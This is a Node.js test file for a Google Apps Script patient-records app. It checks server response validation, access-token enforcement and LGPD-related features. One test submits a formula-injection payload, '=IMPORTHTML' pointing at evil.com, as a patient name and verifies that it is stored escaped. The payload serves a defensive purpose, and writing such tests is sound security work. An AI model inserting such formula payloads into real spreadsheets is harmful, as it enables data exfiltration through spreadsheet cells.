const { test, describe } = require('node:test');
const assert = require('node:assert/strict');

function validateScriptResponse(status, text) {
  if (status !== 200) throw new Error('HTTP ' + status);
  let data;
  try {
    data = JSON.parse(text);
  } catch (e) {
    throw new Error('Resposta inválida do servidor.');
  }
  if (!data || typeof data !== 'object') {
    throw new Error('Formato inesperado.');
  }
  if (data.handled === false) {
    throw new Error(data.error || 'Ação não reconhecida.');
  }
  if (data.success === false) {
    throw new Error(data.error || 'Erro no script.');
  }
  return data;
}

describe('postAction response validation', () => {
  test('accepts valid success JSON', () => {
    const res = validateScriptResponse(200, JSON.stringify({ success: true, handled: true }));
    assert.equal(res.success, true);
  });

  test('throws on HTML error pages from Google Apps Script', () => {
    assert.throws(() => {
      validateScriptResponse(200, '<!DOCTYPE html><html><body>Error</body></html>');
    }, /Resposta inválida/);
  });

  test('throws when handled is false', () => {
    assert.throws(() => {
      validateScriptResponse(200, JSON.stringify({ success: false, handled: false, error: 'Ação não reconhecida' }));
    }, /Ação não reconhecida/);
  });

  test('throws when success is false', () => {
    assert.throws(() => {
      validateScriptResponse(200, JSON.stringify({ success: false, handled: true, error: 'Falha ao gravar' }));
    }, /Falha ao gravar/);
  });
});

describe('Scarlet security & LGPD hardening', () => {
  const fs = require('node:fs');
  const path = require('node:path');
  const vm = require('node:vm');

  const codeGsSource = fs.readFileSync(path.join(__dirname, '..', 'Code.gs'), 'utf8');
  const htmlSource = fs.readFileSync(path.join(__dirname, '..', 'atendimentos.html'), 'utf8');

  function createScarletSandbox(configuredToken = '') {
    const props = new Map();
    if (configuredToken) props.set('ACCESS_TOKEN', configuredToken);
    const sheets = new Map();
    function makeSheet(name) {
      const rows = [];
      return {
        _name: name,
        _rows: rows,
        getName: () => name,
        getLastRow: () => rows.length,
        getMaxColumns: () => Math.max(30, rows[0] ? rows[0].length : 0),
        insertColumnsAfter: () => {},
        setFrozenRows: () => {},
        appendRow: (arr) => { rows.push(arr.slice()); },
        getDataRange: () => ({ getValues: () => (rows.length ? rows.map(r => r.slice()) : [['']]) }),
        getRange: (r, c, nr = 1, nc = 1) => ({
          getValues: () => {
            const out = [];
            for (let i = 0; i < nr; i++) {
              const row = rows[r - 1 + i] || [];
              const sl = [];
              for (let j = 0; j < nc; j++) sl.push(row[c - 1 + j]);
              out.push(sl);
            }
            return out;
          },
          setValue: (v) => {
            while (rows.length < r) rows.push([]);
            while (rows[r - 1].length < c) rows[r - 1].push('');
            rows[r - 1][c - 1] = v;
          },
          setValues: (vals) => {
            for (let i = 0; i < vals.length; i++) {
              const ri = r - 1 + i;
              while (rows.length <= ri) rows.push([]);
              for (let j = 0; j < vals[i].length; j++) {
                const ci = c - 1 + j;
                while (rows[ri].length <= ci) rows[ri].push('');
                rows[ri][ci] = vals[i][j];
              }
            }
          }
        })
      };
    }
    const ss = {
      getSheetByName: (n) => sheets.get(n) || null,
      insertSheet: (n) => { const s = makeSheet(n); sheets.set(n, s); return s; },
      deleteSheet: (sh) => { sheets.delete(sh.getName()); }
    };
    const sandbox = {
      console: { warn: () => {}, log: () => {}, error: () => {} },
      Logger: { log: () => {} },
      Utilities: { getUuid: () => '12345678-1234-1234-1234-1234567890ab' },
      PropertiesService: {
        getScriptProperties: () => ({
          getProperty: (k) => props.get(k) || null,
          setProperty: (k, v) => { props.set(k, v); },
          deleteProperty: (k) => { props.delete(k); }
        })
      },
      SpreadsheetApp: { getActiveSpreadsheet: () => ss },
      LockService: { getScriptLock: () => ({ tryLock: () => true, releaseLock: () => {} }) },
      ContentService: {
        MimeType: { JSON: 'JSON', JAVASCRIPT: 'JS' },
        createTextOutput: (txt) => ({ getContent: () => txt, setMimeType() { return this; } })
      },
      Date, Math, JSON, String, Number, Boolean, Array, Object, RegExp, Error
    };
    vm.createContext(sandbox);
    vm.runInContext(codeGsSource, sandbox);
    return { sandbox, ss };
  }

  test('Code.gs exige ACCESS_TOKEN em doGet, JSONP e doPost quando ativado e bloqueia formula injection', () => {
    const { sandbox, ss } = createScarletSandbox('sc_segredo_teste_999');

    // GET sem token bloqueado
    const getNoTok = JSON.parse(sandbox.doGet({ parameter: {} }).getContent());
    assert.equal(getNoTok.success, false);
    assert.equal(getNoTok.authRequired, true);

    // JSONP sem token bloqueado com callback seguro
    const jsonpBad = sandbox.doGet({ parameter: { callback: 'cbMatrix', token: 'errado' } }).getContent();
    assert.ok(jsonpBad.startsWith('cbMatrix('));
    assert.ok(jsonpBad.includes('"authRequired":true'));

    // POST sem token bloqueado
    const postNoTok = JSON.parse(sandbox.doPost({
      postData: { contents: JSON.stringify({ action: 'create_patient', id: 'p1', nome: 'Teste' }) }
    }).getContent());
    assert.equal(postNoTok.success, false);
    assert.equal(postNoTok.authRequired, true);

    // POST com token valido funciona e neutraliza formula injection
    const postOk = JSON.parse(sandbox.doPost({
      postData: {
        contents: JSON.stringify({
          action: 'create_patient',
          token: 'sc_segredo_teste_999',
          id: 'p1',
          nome: '=IMPORTHTML("https://evil.com","table",1)',
          telefone: '+5516999990000'
        })
      }
    }).getContent());
    assert.equal(postOk.success, true);
    const pacRows = ss.getSheetByName('Pacientes')._rows;
    assert.equal(pacRows[1][1], "'=IMPORTHTML(\"https://evil.com\",\"table\",1)");
    assert.equal(pacRows[1][2], '+5516999990000');

    // GET com token valido libera os dados
    const getOk = JSON.parse(sandbox.doGet({ parameter: { token: 'sc_segredo_teste_999' } }).getContent());
    assert.equal(getOk.success, true);
    assert.equal(getOk.tokenConfigured, true);
    assert.equal(getOk.pacientes.length, 1);
  });

  test('atendimentos.html possui CSP, suporte a token privado, LGPD e limpeza local', () => {
    assert.ok(htmlSource.includes('Content-Security-Policy'));
    assert.ok(htmlSource.includes('id="accessTokenInput"'));
    assert.ok(htmlSource.includes('function getAccessToken()'));
    assert.ok(htmlSource.includes('function openLgpdModal()'));
    assert.ok(htmlSource.includes('function logoutAndWipeLocalDevice()'));
  });
});
